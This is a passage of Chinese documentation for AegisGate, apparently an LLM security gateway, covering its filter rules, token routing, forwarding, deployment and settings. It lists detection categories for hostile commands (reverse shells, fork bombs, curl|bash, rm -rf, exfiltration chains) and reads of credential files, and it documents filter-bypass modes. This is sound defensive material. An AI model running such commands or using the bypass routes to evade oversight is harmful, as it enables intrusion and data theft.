- `tool_call_guard` 的**只读工具豁免已收窄**：`read` / `read_file` / `glob` / `grep`（采集面）与 `webfetch` / `web_fetch` / `web_search` / `browser` / `search`（出口面）不再整类跳过 `dangerous_param_patterns`——它们恰是外泄链的两端。命中走**独立的 action key** `readonly_param`，默认 `observe`：**只记录，不抬分、不设 `requires_human_review`**。这一条是必须的：`review` 会设 `requires_human_review`，非流式下 `_needs_confirmation` 据此走自动遮挡，整个工具调用被替换为占位符——而 `read ~/.ssh/config`、`grep -r /etc/passwd` 是日常运维动作。`todowrite` / `task` / `submit` / `notebook_edit` 既不读文件也不上网，仍整类豁免。两端检查的模式集不同：采集侧过全量 `dangerous_param_patterns`，出口侧跳过 `sensitive_file_access` / `path_traversal` / `ssh_key_access`——它们只上网、不碰文件系统，一条「怎么读 /etc/passwd」的搜索是关于文件读的问题，不是一次文件读。
- `request_sanitizer` 命中 `secret_exfiltration` / `privilege_escalation` / `rule_bypass` 时，`review` 档会把风险分抬到 0.6 并打 `request_*` 标签（与 `leak_check` 一致），**不拦截**。此前该分支只有 `block` 会做事，而这三类默认都配成 `review`，等于纯日志。

**分级变形策略**：

- **极度危险指令**（`rm -rf`、SQL 注入、反弹 shell、fork bomb、`curl|bash`、`dd if=of=`、`mkfs`、`powershell -enc` 等）：片段被完全替换为 `【AegisGate已处理危险疑似片段】`，**原文不会出现在返回中**。该模式集由代码在启动时合成（`router.py::_critical_danger_patterns`），来源为 `anomaly_detector.command_patterns` 中的 8 类严重规则、`sanitizer.force_block_command_patterns`（含两条 `exfil_chain_*`，**这条来源不受 `AEGIS_STRICT_COMMAND_BLOCK_ENABLED` 把关**）、`privilege_guard.blocked_patterns` 与 13 条硬编码 shell 模式；具体条数随 `security_filters.yaml` 变动。
- **一般危险片段**（系统提示词泄露、可疑权限操作等）：使用 chunked-hyphen 分词变形（如 `dev-elo-per mes-sag-e`）。

建议：

1. LLM 主链路用 `v1`（具备完整安全过滤与审计）。
2. 通用 HTTP 安检用 `v2`（命中即阻断，响应更直接）。
3. 外部 MCP / Skill（涉及外部网站访问）同样支持走 `v1` 或 `v2` 网关路径；默认建议优先走 `v1`，安全检查更全面、使用方式与普通模型请求一致。

## 2. 接入模型

当前支持两种接入模式：

- `v1` 默认上游直连模式：配置 `AEGIS_UPSTREAM_BASE_URL` 后，**仅限 localhost / 内网客户端**直接请求 `/v1/...`（适合单上游、可信内网、零注册）。
- token 路由模式：
  - `v1`：`/v1/__gw__/t/<token>/...`（**一个 token 绑定一个 upstream_base URL**）
  - `v2`：`/v2/__gw__/t/<token>/...`（可复用 v1 的 token；实际转发目标由 `x-target-url` 指定，不绑定 `upstream_base`）

### 2.0 v1 默认上游直连（仅 localhost / 内网客户端）

当 `AEGIS_UPSTREAM_BASE_URL` 已配置时，可直接请求：

```bash
curl -X POST http://127.0.0.1:18080/v1/responses \
  -H "Content-Type: application/json" \
  -d '{"model":"gpt-5.4-mini","input":"hello"}'
```

建议：

1. 上游使用 v1 基路径，例如 `AEGIS_UPSTREAM_BASE_URL=http://localhost:8317/v1`。
2. 该模式只适合 localhost / 内网来源；外部来源访问非 token `/v1/...` 会收到 `403 token_route_required`。**例外**：若请求携带正确的 `x-aegis-proxy-token`（值为 `config/aegis_proxy_token.key`），则不再校验来源 IP——这是给前置反向代理用的互信通道，详见 §1.7 自定义 HTTP 头。
3. 该模式仅适用于 `v1`；`v2` 仍必须使用 token 路径，并额外配置 `AEGIS_V2_TARGET_ALLOWLIST`。
4. 多上游场景建议使用 token 路径或端口路由（`/v1/__gw__/t/{端口号}/...`），而不是此模式。

### 2.1 Token 注册（多上游/多租户推荐）

先注册一次，之后客户端只配置 token baseUrl，不再每次传网关头。

注册：

```bash
# gateway_key 的值即 config/aegis_gateway.key 文件内容（cat config/aegis_gateway.key 查看）
curl -X POST http://127.0.0.1:18080/__gw__/register \
  -H "Content-Type: application/json" \
  -d '{"upstream_base":"https://remote-upstream.example.com/v1","gateway_key":"<YOUR_GATEWAY_KEY>","whitelist_key":["bn_key","okx_key"]}'
```

返回：

```json
{
  "token": "ExampleToken24CharsAbc12",
  "baseUrl": "http://127.0.0.1:18080/v1/__gw__/t/ExampleToken24CharsAbc12",
  "whitelist_key": ["bn_key", "okx_key"]
}
```

说明：

1. token 长度为 24 位纯字母数字（`a-zA-Z0-9`，不含 `-` `_` 等符号），约 142 位熵。
2. `v1` 必须是一对一：一个 token 对应一个 `upstream_base` URL（不支持 `upstream_base` 传 list）。
3. `v2` 可复用该 token，因为 v2 转发目标由 `x-target-url` 决定，不绑定 `upstream_base`。
4. `whitelist_key` 可选，支持字符串/数组（集合语义去重）。命中这些字段名的键值片段会跳过请求体脱敏，例如 `bn_key=...`、`"bn_key": {...}`、URL 参数 `?bn_key=...`。字段名会被统一转小写，且必须匹配 `^[A-Za-z0-9_][A-Za-z0-9_.-]{0,63}$`；不匹配的键**会被静默丢弃**，请以返回体中的 `whitelist_key` 为准核对实际生效值。
5. 所有管理端点（register/lookup/add/remove/unregister）都需要在请求体中提供 `gateway_key`，其值即 `config/aegis_gateway.key` 文件内容（`cat config/aegis_gateway.key` 查看）。

然后请求：

```bash
curl -X POST http://127.0.0.1:18080/v1/__gw__/t/ExampleToken24CharsAbc12/responses \
  -H "Content-Type: application/json" \
  -d '{"model":"gpt-5.4-mini","input":"hello"}'
```

v2 请求示例（原始目标放请求头）：

```bash
curl -X POST http://127.0.0.1:18080/v2/__gw__/t/ExampleToken24CharsAbc12/proxy \
  -H "Content-Type: application/json" \
  -H "x-target-url: https://httpbin.org/post" \
  -d '{"api_key":"sk-test-1234567890","message":"hello"}'
```

说明：`v2` 仅识别 `x-target-url` 请求头，头值必须是完整的 `http://` 或 `https://` URL，且目标主机需先加入 `AEGIS_V2_TARGET_ALLOWLIST`。

辅助接口：

- 查询：`POST /__gw__/lookup`
- 删除：`POST /__gw__/unregister`
- 追加白名单：`POST /__gw__/add`（必填：`token`、`gateway_key`、`whitelist_key`(list)；可选：`upstream_base`，传入则替换该 token 绑定上游）
- 减少白名单：`POST /__gw__/remove`（必填：`token`、`gateway_key`、`whitelist_key`(list)）

> 若使用 Caddy 对外暴露，建议在 Caddyfile 中阻断 `/__gw__/*` 管理端点（参见 Caddy 配置示例）。注册/查询/变更请通过 `127.0.0.1:18080` 或内网入口执行。

追加示例（在原 whitelist 基础上增加；可选替换 upstream_base）：

```bash
curl -X POST http://127.0.0.1:18080/__gw__/add \
  -H "Content-Type: application/json" \
  -d '{"token":"ExampleToken24CharsAbc12","gateway_key":"<YOUR_GATEWAY_KEY>","whitelist_key":["bn_key","okx_key"],"upstream_base":"https://remote-upstream-2.example.com/v1"}'
```

减少示例（从原 whitelist 中删除）：

```bash
curl -X POST http://127.0.0.1:18080/__gw__/remove \
  -H "Content-Type: application/json" \
  -d '{"token":"ExampleToken24CharsAbc12","gateway_key":"<YOUR_GATEWAY_KEY>","whitelist_key":["okx_key"]}'
```

### 2.2 协议转换（Anthropic → OpenAI）

当 token 配置了 `"compat": "openai_chat"` 时，网关自动将 Anthropic `/v1/messages` 请求转为 OpenAI `/v1/responses` 格式，并将响应转回。Claude Code 和 Anthropic SDK 无需改代码即可对接 OpenAI 兼容上游。

**配置步骤：**

1. 在 `config/gw_tokens.json` 中注册 compat token（`upstream_base` 可选，走端口路径时不需要）：
   ```json
   {
     "tokens": {
       "claude-to-gpt": {
         "compat": "openai_chat"
       }
     }
   }
   ```

2. 在 `config/model_map.json` 中配置全局模型映射：
   ```json
   {
     "map": {
       "claude-opus-4-20250514": "gpt-5.4",
       "claude-sonnet-4-20250514": "gpt-5.4",
       "claude-haiku-4-5-20251001": "gpt-5.4-mini"
     }
   }
   ```

3. 放开 compat 端口路由并配置客户端（`AEGIS_COMPAT_ALLOWED_PORTS` 默认空＝拒绝所有端口路由，必须显式放开，否则返回 `403 port_not_allowed`）：
   ```bash
   # 放开 compat 端口路由（默认空＝全部拒绝）
   export AEGIS_COMPAT_ALLOWED_PORTS=8317

   # 客户端（以 Claude Code 为例）
   export ANTHROPIC_BASE_URL=http://<网关IP>:18080/v1/__gw__/t/claude-to-gpt/8317
   ```

**URL 形式：**

| URL | 行为 |
|-----|------|
| `/v1/__gw__/t/claude-to-gpt/8317/messages` | Messages → Responses → `:8317` → 响应转回 Messages |
| `/v1/__gw__/t/claude-to-gpt/8317__redact/messages` | 同上 + 仅 PII 脱敏 |
| `/v1/__gw__/t/claude-to-gpt/8317__passthrough/messages` | 同上 + 跳过所有过滤 |
| `/v1/__gw__/t/8317/messages` | 原样透传（无转换） |

**模型映射优先级：** token 级 `model_map` > 全局 `config/model_map.json` > token 级 `default_model` > `gpt-5.4`（默认）

**允许的目标模型：** `gpt-5`、`gpt-5.2`、`gpt-5.4`、`gpt-5.4-mini`、`gpt-5.2-codex`、`gpt-5.3-codex`

接入新上游模型无需改代码：在 `config/model_map.json` 的 `allowed_models` 数组中追加即可，它与内置清单取并集——内置集合是下界，配置只能增加、不能删除或清空。注意 `config/model_map.json` 仅在启动时读取，修改后需重启网关。

### 2.3 过滤模式（`token__redact` / `token__passthrough`）

在 token 后追加 `__redact` 或 `__passthrough` 后缀，可按需切换网关对该请求的过滤行为：

| 模式 | URL 示例 | 行为 |
|------|----------|------|
| **默认**（全保护） | `/v1/__gw__/t/ExampleToken24CharsAbc12/chat/completions` | 执行策略中全部已启用的过滤器 |
| **仅脱敏**（`__redact`） | `/v1/__gw__/t/ExampleToken24CharsAbc12__redact/chat/completions` | 仅执行脱敏相关过滤器（`exact_value_redaction`、`redaction`、`restoration`），跳过安全检测 |
| **直接穿透**（`__passthrough`） | `/v1/__gw__/t/ExampleToken24CharsAbc12__passthrough/chat/completions` | 跳过所有过滤器，请求/响应直接转发到上游 |

**使用示例（端口路由）：**

```bash
# 全保护（默认） — 全部安全过滤器生效
curl http://gateway:18080/v1/__gw__/t/8317/chat/completions ...

# 仅脱敏 — PII/密钥替换，跳过注入检测和响应拦截
curl http://gateway:18080/v1/__gw__/t/8317__redact/chat/completions ...

# 直接穿透 — 零过滤，请求/响应直接转发上游
curl http://gateway:18080/v1/__gw__/t/8317__passthrough/chat/completions ...
```

说明：

1. 过滤模式仅对当前请求生效，不改变 token 本身的注册状态。
2. 端口路由同样支持：`/v1/__gw__/t/8317__redact/...`、`/v1/__gw__/t/8317__passthrough/...`。
3. 无效的模式名（如 `__foo`）会返回 `400 invalid_filter_mode`。
4. 客户端自带的 `x-aegis-filter-mode` Header 会被剥离；如需切换模式，请使用 token URL 后缀。
5. 审计日志会记录使用的过滤模式（`filter_mode:redact` 或 `filter_mode:passthrough` 安全标签）。
6. `passthrough` 模式跳过所有安全过滤器，但仍保留最小协议兼容层：会剥离网关内部字段，并保留 Chat/Responses 的参数兼容转换，避免上游因请求格式不兼容返回 `400`。
7. **安全提示**：`passthrough` 模式跳过所有安全检查，建议仅在受信环境或调试场景使用。
8. **公网提示**：默认情况下，纯数字端口 token（1024–65535）与 `__passthrough` 模式会被公网/非内网客户端拒绝；对公网请使用随机 token（推荐），或启用 HMAC / 显式放开开关。

### 2.4 Claude 接入快速示例

```bash
# 非流式
curl -X POST 'http://127.0.0.1:18080/v1/__gw__/t/<TOKEN>/messages' \
  -H 'Content-Type: application/json' \
  -d '{"model":"claude-sonnet-4-6","max_tokens":128,"messages":[{"role":"user","content":"hello"}]}'

# 流式
curl -N -X POST 'http://127.0.0.1:18080/v1/__gw__/t/<TOKEN>/messages' \
  -H 'Content-Type: application/json' \
  -d '{"model":"claude-sonnet-4-6","stream":true,"max_tokens":128,"messages":[{"role":"user","content":"hi"}]}'
```

更多终端/客户端（Codex CLI、Cherry、VS Code、Cursor、WSL2）接入见：

- [OTHER_TERMINAL_CLIENTS_USAGE.md](OTHER_TERMINAL_CLIENTS_USAGE.md)

外部 MCP / Skill 对外网站访问接入建议：

1. 可走 `v1`：`/v1/__gw__/t/<TOKEN>/...`（推荐，检查链路更完整）。
2. 可走 `v2`：`/v2/__gw__/t/<TOKEN>/...`（通用 HTTP 代理模式，需 `x-target-url`，且目标主机需加入 `AEGIS_V2_TARGET_ALLOWLIST`）。

### 2.5 整域名转发（baseUrl = 网关域名）

不想把路由键塞进 URL 路径时，可以按**客户端域名**路由：客户端 baseUrl 直接用网关域名，形状与上游原始地址一致，只改域名即可接入（sub2api / CLIProxyAPI / AIClient-2-API 等）。

```
客户端 → https://api.ag.example.com/v1/chat/completions → AegisGate → http://127.0.0.1:8317/v1/chat/completions
```

1. 启动态打开开关（两项均为启动时固定）：

```bash
AEGIS_ENABLE_GATEWAY_FORWARD=true
AEGIS_TRUSTED_PROXY_IPS=127.0.0.1   # 前置反代时必填
```

2. 在 `config/gw_forwards.json`（或控制台「网关转发」面板）添加规则。`upstream_base` 填上游**根地址，不带 `/v1`**，整域名路径原样透传；模板见 [config/gw_forwards.json.example](config/gw_forwards.json.example)。

```json
{
  "version": 1,
  "forwards": {
    "api.ag.example.com": {
      "enabled": true,
      "upstream_base": "http://127.0.0.1:8317",
      "expose": "internal",
      "filters": { "mode": "policy" }
    }
  }
}
```

3. 客户端 baseUrl 指向 `https://api.ag.example.com`。

命中域名后的分流：

| 请求 | 落点 | 过滤 |
|------|------|------|
| `POST /v1/chat/completions`、`/v1/responses`、`/v1/messages` | V1 对应 handler | 按规则的 `filters` |
| 其余路径与方法（含其它 `/v1` POST、`/v2/*`、`/relay/*`、上游自己的管理台 / OAuth 回调 / 静态资源） | 原样转发到 `upstream_base` | 无 |
| `/__gw__`、`/metrics`、`/health`、`/ready`、`/`、`/robots.txt`、`/favicon.ico` | 网关自身（永不转发） | — |
| `/__ui__`（控制台） | 永不转发，且在转发域名上**不提供**：403 `forward_console_blocked` | — |

每条规则带一整套过滤开关（`filters.mode: "custom"`），可打开全局关掉的过滤器，也可关掉全局开着的。`redaction` 与 `exact_value_redaction` 是基线：`public` 规则要关它们，必须启动态 `AEGIS_FORWARD_ALLOW_PUBLIC_BASELINE_OFF=true` 显式授权，否则该条目拒载。

启用前需要知道的边界：

- **本层不鉴权，只选目的地。** 真实凭据是客户端自带、透传给上游的 `Authorization`。`expose: "internal"`（默认）只允许内网客户端；`expose: "public"` 对任何能设置 `Host` 的客户端开放。
- **同一转发域名上的所有客户端共享一个 tenant 与会话 / 工具缓存命名空间**，等同于一群客户端共用一个 token。需要按客户端隔离，请用 token 路径。
- **前置条件**：`AEGIS_ENFORCE_LOOPBACK_ONLY` 默认 `true`，boundary 会拒绝所有非本机对端；除非唯一对端是同机反代，否则需设为 `false`。经反代时 `AEGIS_TRUSTED_PROXY_IPS` 必须包含该反代，否则所有转发请求都会被判为公网客户端。
- **`AEGIS_ENABLE_REQUEST_HMAC_AUTH=true` 与转发互斥**：HMAC 对所有非 passthrough 请求强制签名，浏览器访问转发域名无法提供签名；两者同开时转发表拒绝加载，控制台也拒绝修改转发表。
- **上游命中 `AEGIS_UPSTREAM_WHITELIST_URL_LIST` 时**，三条 LLM 路由整管线跳过，该规则的过滤开关不生效；启动日志与控制台会标出。
- **三条 LLM 路由的流式响应会为安全扫描滞后转发**：受滞后的 SSE 事件要等上游再发出 `AEGIS_STREAM_SCAN_INTERVAL_CHUNKS × 2`（默认 8）个同类事件、或回复结束后才放行。受滞后的是 chat completions / responses 上带文本的事件，以及 messages 上全部 `message_*` / `content_block_*` 事件。所以首个受滞后事件要等到上游第 9 个这类事件，之后按上游节奏逐条到达；短回复基本整段到达。其他路径上的 SSE（透传面）不缓冲。调低该值可缩短等待，代价是扫描更频繁（需重启）。
- **fail-closed**：`gw_forwards.json` 解析失败或 `version` 不是 `1` 时，网关已知的全部域名一律 403 `forward_config_invalid`（连续多次保存坏文件也不会放行），控制台在文件修好或删除前不会覆盖它；单条非法只影响该域名。重启也不会放行：上次成功加载的域名清单记在 `config/.gw_forwards.json.hosts`（0600），文件能解析时也会拒绝其中列出的域名；删除规则文件表示不再转发，清单随之删除。
- 保留路径会被遮蔽：上游如果也用 `/metrics`、`/health`，这些路径不会到达上游；规则停用或非法时保留路径照常由网关响应。
- **控制台不在转发域名上提供**：转发域名承载上游自己的页面与脚本，与控制台同源会让上游脚本读取 CSRF token、带会话 cookie 调管理接口或截获登录表单。任何命中的转发域名上 `/__ui__*` 一律 403 `forward_console_blocked`，请用网关自身地址（如 `http://127.0.0.1:18080/__ui__`）打开控制台。
- 带 `Content-Length` 的上传流式透传，无 `Content-Length` 的上传会被缓冲；两者上限都取 `AEGIS_FORWARD_MAX_REQUEST_BODY_BYTES`、`AEGIS_V2_MAX_REQUEST_BODY_BYTES` 与 `AEGIS_MAX_REQUEST_BODY_BYTES` 中的最大值，对所有方法生效。
- 只改写响应**头**（`Location`、`Set-Cookie` 的 Domain、`Access-Control-Allow-Origin`），不改写响应体：上游 HTML / JS / JSON 里写死的自身地址不会被替换。上游的 `Date` / `Server` 不转发（运行网关的服务器 uvicorn 会写自己的）；响应体按上游编码原样透传，所以客户端没带 `Accept-Encoding` 时，发往上游的是 `Accept-Encoding: identity`。不支持 WebSocket；GET/POST/PUT/PATCH/DELETE/HEAD/OPTIONS 以外的方法返回 405。
- 转发类请求头（透传路径与三条 LLM 路由相同）：对端不是可信代理时，`X-Forwarded-For` / `X-Real-IP` / `Forwarded` 会被替换为真实对端；对端是可信代理时，`X-Forwarded-*` 沿用代理的值，`X-Real-IP` 按解析出的客户端 IP 重写，`Forwarded` 删除。控制台自己的 `aegis_ui_*` cookie 既不转发给上游，也不接受上游下发。
- 审计：三条 LLM 路由的审计记录在 `security_boundary` 里带 `forward_host` / `forward_mode` / `forward_branch`；透传请求每次写一条 `event: forward_passthrough` 记录（域名、过滤模式、方法、不含 query 的路径、状态码、客户端 IP），被 boundary 在路由前拒绝的也会记录；控制台修改规则的审计记录带新旧 `upstream_base`、暴露面与过滤开关。
- 转发域名上的 `/v2/*` 与 `/relay/*` 一律透传，不进网关自己的 v2 / relay 路由。

## 3. 本地开发与本地 UI

本节保留本地开发启动命令；Web UI 的单独说明见 `WEBUI-QUICKSTART.md`。

### 3.1 直接用 launcher 启动（推荐）

仓库根目录提供了一键启动入口：`aegisgate-local.py`。

```bash
python aegisgate-local.py install   # 首次安装依赖
python aegisgate-local.py init      # 初始化 config/.env 和默认策略文件
python aegisgate-local.py start     # 后台启动网关
```

完整子命令（含 `status` / `logs` / `restart` / `stop` / `open-ui`）与可用参数见 [WEBUI-QUICKSTART.md](WEBUI-QUICKSTART.md)。

启动成功后默认访问：

```text
API: http://127.0.0.1:18080
UI:  http://127.0.0.1:18080/__ui__/login
```

> **登录说明**：本地 UI 默认仅允许 loopback 访问，登录密码为 `config/aegis_gateway.key` 文件内容；如需允许内网访问，显式设置 `AEGIS_LOCAL_UI_ALLOW_INTERNAL_NETWORK=true`。
>
> **密钥轮换**：控制台轮换 `config/aegis_proxy_token.key` 时，网关进程内的 proxy token 在写文件成功后立即生效。Caddy 仍只在启动时读一次该 token，因此 Caddy 转发的请求在 Caddy 重载前不会自动换成新 token。已设置 `AEGIS_ENCRYPTION_KEY` 时控制台拒绝轮换 Fernet 密钥（运行时读的是环境变量，写文件不会生效）；上一把 Fernet 密钥保存失败时轮换中止，当前密钥文件保持不变。

说明：

- `start` 会在需要时自动创建 `.venv`、安装项目依赖、执行 `aegisgate.init_config`，并以后台方式启动网关
- launcher 会把自身状态与输出写入 `logs/launcher/`
- 若当前环境下项目默认 sqlite 路径不可用，launcher 会自动切换到用户本地状态目录中的 sqlite 文件，避免启动失败

### 3.2 手动开发启动

安装：

```bash
python -m pip install -e .
# 可选
python -m pip install -e .[redis]
python -m pip install -e .[postgres]
```

启动：

```bash
uvicorn aegisgate.core.gateway:app --host 127.0.0.1 --port 18080 --reload --no-proxy-headers
```

健康检查：

```bash
curl http://127.0.0.1:18080/health
```

就绪检查（readiness）：

```bash
curl http://127.0.0.1:18080/ready
```

响应体里有 `checks` 映射和 `degraded_checks` 列表。其中两项**只上报、不影响就绪判定**：

- 规则文件在磁盘上解析不了时，`security_rules` 会显示 `stale: <错误>`。此时网关仍在执行
  最后一次成功加载的那份规则，因此依然可以服务；而所有副本读的是同一个文件，在这里让就绪
  失败会把它们同时摘掉，把一个配置笔误变成一次故障。
- 有效风险阈值被 clamp 到高于 `action_map` 能给出的任何分数时，`risk_gate` 会显示
  `unreachable: security_level=… effective_threshold=…`。此时所有「只抬 risk、不设
  disposition」的 `block` 条目都是空转。在 `AEGIS_SECURITY_LEVEL=low` 下这就是该档位的
  定义，不是故障，所以不参与就绪判定；上报是因为**另一条到达同一状态的路径是回归**——
  而在此之前这个条件在任何地方都没有出口。直接设 `disposition` 的过滤器不受影响，这正是
  这类失效只坏一半、很难被发现的原因。

**请对 `degraded_checks` 告警，而不是只看状态码。**

UI 检查：

```bash
curl -I http://127.0.0.1:18080/__ui__/login
```

## 4. Docker 部署（配置/日志/token 持久化到宿主机）

本仓库默认基础部署（`docker-compose.yml`）仅启动 AegisGate，并把关键数据挂到宿主机：

- `./config`：策略、`.env`、`gw_tokens.json`
- `./logs`：`aegisgate.db`、`audit.jsonl`、`aegisgate.log`

基础模式启动：

```bash
# stock compose 不需要创建 external network
docker compose up -d --build
```

说明：

- 默认 `docker-compose.yml` 只启动 AegisGate，使用 Compose 默认内部网络，不要求预先创建外部网络。
- 默认不会注入 `AEGIS_DOCKER_UPSTREAMS`，因此不会把不可达的 Docker 服务名写入 token 表。
- 如果需要连接 CLIProxyAPI、Sub2API 或 AIClient-2-API，请创建对应外部网络，并使用匹配的 `docker-compose.integrations.<provider>.yml` overlay；不要把外部联调配置混入基础 Compose。

默认端口策略：

- `127.0.0.1:18080:18080`：仅宿主机本机可访问，不对公网直接暴露。
- `expose: 18080`：同 Docker 网络内其它容器可通过服务名 `aegisgate:18080` 访问。
- `extra_hosts: host.docker.internal:host-gateway`：容器内可访问宿主机服务（Linux/WSL2 也可用）。
- 对公网暴露时，在网关前加 Caddy 做 TLS（参见上方 Caddy 配置示例）。

**改端口 / 上游也在 Docker 中的情况**：

网关默认监听 `18080`。如需改为其他端口（如 `28080`），需同时修改三处：

```yaml
# docker-compose.yml
ports:
  - "127.0.0.1:28080:28080"    # ① 宿主机映射
expose:
  - "28080"                     # ② 容器间暴露
environment:
  AEGIS_PORT: "28080"           # ③ 网关监听端口，同时决定控制台渲染的客户端 Base URL
```

镜像的启动命令读 `AEGIS_PORT`（缺省 `18080`），所以改这三处即可，不需要动 Dockerfile。
`Dockerfile` 里的 `EXPOSE 18080` 只是声明性的，不发布端口、也不跟随 `AEGIS_PORT`。

`AEGIS_HOST` **不参与容器内的监听地址**：镜像固定绑 `0.0.0.0`，容器的网络边界是上面的端口映射而不是监听地址。裸机部署时才由 uvicorn 的 `--host` 或 launcher 决定。

上游服务也在 Docker 运行时，端口自动路由通过 `host.docker.internal` 访问宿主机端口。上游容器需要两项配置才能让网关到达：

```yaml
# 上游服务的 docker-compose.yml（示例：CLIProxyAPI）
services:
  cliproxy:
    ports:
      - "127.0.0.1:8317:8317"              # ① 映射端口到宿主机
    extra_hosts:
      - "host.docker.internal:host-gateway" # ② 让容器能解析 host.docker.internal
```

- `ports`：将上游端口映射到宿主机，网关容器通过 `host.docker.internal:8317` 才能到达
- `extra_hosts`：Linux/WSL2 默认不自动添加 `host.docker.internal`，需显式配置（macOS/Windows Docker Desktop 已内置）

缺少任一项，网关请求 `host.docker.internal:8317` 会连接失败。AegisGate 自身的 compose 已包含这两项配置。

查看日志：

```bash
docker compose logs -f aegisgate
```

连通性快速自检（注册 + 响应）：

```bash
# 0) 查看网关密钥（保存在 config/aegis_gateway.key，首次启动自动生成）
cat config/aegis_gateway.key

# 1) 宿主机 -> 容器：健康检查
curl -sS http://127.0.0.1:18080/health

# 2) 宿主机 -> 容器：注册 token（gateway_key 用上面查到的值）
curl -sS -X POST http://127.0.0.1:18080/__gw__/register \
  -H "Content-Type: application/json" \
  -d '{"upstream_base":"https://your-real-upstream.example.com/v1","gateway_key":"<YOUR_GATEWAY_KEY>"}'

# 3) 同网络容器 -> aegisgate（需要在同一 compose network）
docker run --rm --network $(basename "$PWD")_default curlimages/curl:8.10.1 \
  -sS http://aegisgate:18080/health
```

校验 token 是否持久化：

1. 调 `POST /__gw__/register` 注册 token。
2. 确认宿主机出现 `./config/gw_tokens.json`。
3. 执行 `docker compose restart aegisgate`。
4. 用原 token 继续请求，应可正常使用（除非手动 `unregister` 或未注册）。

## 5. 关键环境变量

`docker-compose.yml` 的 `environment:` 已经设置的键在 `config/.env.example` 里保持注释，复制示例不会给它们赋值。只要某个 `AEGIS_*` 键出现在进程环境中（包括 Compose 插值得到的空串），启动和热更新都以进程环境为准，控制台对应字段只读。裸机需要不同取值时再取消注释。表中的默认值是键未设置时的代码默认值。`AEGIS_ENFORCE_LOOPBACK_ONLY` 启动后即固定。

| 变量 | 说明 | 默认值 |
|---|---|---|
| `AEGIS_GATEWAY_KEY` | 网关密钥（可选，Docker/CI 覆盖用）；默认从 `config/aegis_gateway.key` 自动加载，首次启动自动生成 | 文件加载 |
| `AEGIS_ENCRYPTION_KEY` | 脱敏映射加密密钥（Fernet AES-128-CBC+HMAC，留空自动生成到 `config/aegis_fernet.key`） | 空（自动生成） |
| `AEGIS_LOG_LEVEL` | 日志等级 | `info` |
| `AEGIS_LOG_FULL_REQUEST_BODY` | DEBUG 下是否打印有界且凭据脱敏的 JSON 请求体；非 JSON 正文仍不输出原文 | `false` |
| `AEGIS_ENFORCE_LOOPBACK_ONLY` | 仅允许本机访问 | `true` |
| `AEGIS_TRUSTED_PROXY_IPS` | 可信反向代理 IP（逗号分隔，支持 CIDR 如 `172.16.0.0/12`）；仅这些 IP 的 XFF 会被信任，并且从右向左跳过仍是受信代理的跳。本机 Caddy 可设 `127.0.0.1`。nginx 请写 `proxy_set_header X-Forwarded-For $remote_addr;`（与 Caddy 的 `{remote_host}` 一样覆盖客户端自带的值）。改此项需重启；`AEGIS_XFF_STRICT_INTERNAL=false` **回滚不了**它对 `_real_client_ip` / 限流键的影响。uvicorn 需带 `--no-proxy-headers` 启动（launcher 与 Dockerfile 已带）：它自己的默认行为信任 127.0.0.1，会在网关之前用 `X-Forwarded-For` 替换对端 | 空 |
| `AEGIS_XFF_STRICT_INTERNAL` | 存在 XFF 且直连非可信代理时，将 admin / 默认 `/v1` / UI / `AEGIS_UPSTREAM_WHITELIST_URL_LIST` 旁路视为公网。置 `false` 可临时回到旧判定。需重启 | `true` |
| `AEGIS_ENABLE_REQUEST_HMAC_AUTH` | 开启 HMAC 验签 | `false` |
| `AEGIS_UPSTREAM_BASE_URL` | v1 默认上游（仅 localhost / 内网客户端可直连 `/v1/...`） | 空 |
| `AEGIS_UPSTREAM_WHITELIST_URL_LIST` | 白名单上游（逗号分隔）。命中的上游**整体旁路请求与响应双侧过滤管道，包含 PII 脱敏**，效果等同 `__passthrough`；仅用于完全可信上游。公网客户端默认不能走这条旁路，除非显式打开 `AEGIS_ALLOW_PUBLIC_UPSTREAM_WHITELIST` | 空 |
| `AEGIS_ALLOW_PUBLIC_UPSTREAM_WHITELIST` | 是否允许公网/非内网客户端使用上游白名单旁路（危险；默认仅内网，与 `__passthrough` 对齐） | `false` |
| `AEGIS_STORAGE_FAILURE_ACTION` | 存储后端故障时的行为：`block`（安全默认，拒绝请求）或 `forward`（**仅**豁免映射/审计的持久化失败，不改变过滤判定与响应侧 block；未登记的请求侧过滤器仍 fail-closed） | `block` |
| `AEGIS_MAX_MULTIPART_BODY_BYTES` | multipart 请求体上限（`/v1/files`、`/v1/images/edits`、`/v1/images/variations`） | `60000000` |
| `AEGIS_V2_MAX_REQUEST_BODY_BYTES` | v2 请求体上限（所有 HTTP 方法均有界读取） | `64000000` |
| `AEGIS_V2_MAX_RESPONSE_BODY_BYTES` | v2 非流式响应最大缓冲字节数（解码后） | `16000000` |
| `AEGIS_V2_POOL_TIMEOUT_SECONDS` | v2 连接池等待上限，与长读超时分离 | `10` |
| `AEGIS_ENABLE_GATEWAY_FORWARD` | 开启整域名（按 Host）转发，规则在 `config/gw_forwards.json`。需重启 | `false` |
| `AEGIS_FORWARD_ALLOW_PUBLIC_BASELINE_OFF` | 是否允许 `expose: public` 规则关闭基线脱敏。需重启 | `false` |
| `AEGIS_GW_FORWARDS_PATH` | 转发规则文件路径 | `config/gw_forwards.json` |
| `AEGIS_FORWARD_MAX_REQUEST_BODY_BYTES` | 转发请求体上限（实际取本值、v2 上限与 `AEGIS_MAX_REQUEST_BODY_BYTES` 中的最大值） | `64000000` |
| `AEGIS_FILTER_PIPELINE_TIMEOUT_S` | 过滤管道超时（秒） | `90.0` |
| `AEGIS_REQUEST_PIPELINE_TIMEOUT_ACTION` | 请求过滤超时动作：`block`（安全默认）或 `pass`（兼容旧行为） | `block` |
| `AEGIS_ADMIN_RATE_LIMIT_PER_MINUTE` | 管理端点每 IP 每分钟最大请求数 | `30` |
| `AEGIS_STORAGE_BACKEND` | `sqlite`/`redis`/`postgres` | `sqlite` |
| `AEGIS_SQLITE_DB_PATH` | sqlite 文件路径 | `logs/aegisgate.db` |
| `AEGIS_AUDIT_LOG_PATH` | 审计日志路径 | `logs/audit.jsonl` |
| `AEGIS_AUDIT_LOG_MAX_BYTES` | 审计活动文件大小上限，超过后轮转 | `50000000` |
| `AEGIS_AUDIT_LOG_RETENTION_DAYS` | 审计轮转文件保留天数 | `14` |
| `AEGIS_ENABLE_DANGEROUS_RESPONSE_LOG` | 是否保存响应侧危险样本日志 | `false` |
